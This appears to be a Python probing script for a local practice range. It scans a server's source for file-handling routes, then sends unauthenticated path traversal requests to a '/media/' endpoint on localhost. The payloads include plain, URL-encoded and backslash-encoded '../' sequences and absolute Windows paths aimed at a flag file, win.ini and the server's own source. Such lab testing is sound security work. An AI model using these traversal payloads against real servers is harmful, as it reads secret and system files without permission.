# -*- coding: utf-8 -*-
import re, json, sys
import requests

SRC = r"D:\Artex\tools\range\range_server.py"
s = open(SRC, encoding="utf-8").read()
lines = s.splitlines()
print("== source size:", len(s), "lines:", len(lines))
print("== relevant source lines ==")
for i, l in enumerate(lines, 1):
    if any(k in l for k in ["MEDIA", "media", "do_GET", "do_POST", "_session(", "render/run",
                            "render/template", "/api/import", "FILES_ROOT", "USERS", "normpath", "join("]):
        print(i, l)

BASE = "http://127.0.0.1:8890"
tests = [
    "/media/logo.txt",
    "/media/../secret/flag.txt",
    "/media/..%2fsecret%2fflag.txt",
    "/media/%2e%2e%2fsecret%2fflag.txt",
    "/media/..%5csecret%5cflag.txt",
    "/media/..%5c..%5cdata%5crange_level.txt",
    "/media/../data/range_level.txt",
    "/media/D:%5CArtex%5Cdata%5Crange_level.txt",
    "/media/D:%5CArtex%5Ctools%5Crange%5Cfiles%5Csecret%5Cflag.txt",
    "/media/D:%5CWindows%5Cwin.ini",
    "/media/C:%5CWindows%5Cwin.ini",
    "/media/D:%5CArtex%5Ctools%5Crange%5Crange_server.py",
    "/media/D:%5CArtex%5Cdata%5Ctasks%5C717%5Ci6961%5C..%5C..%5C..%5Crange_level.txt",
    "/media/",
    "/media",
    "/media/nope.txt",
]
print("\n== HTTP matrix (no auth) ==")
for t in tests:
    try:
        r = requests.get(BASE + t, timeout=5)
        body = r.text
        print("[%d] %-70s len=%d body=%s" % (r.status_code, t, len(body), body[:220].replace("\n", " ")))
    except Exception as e:
        print("[ERR] %-70s %r" % (t, e))
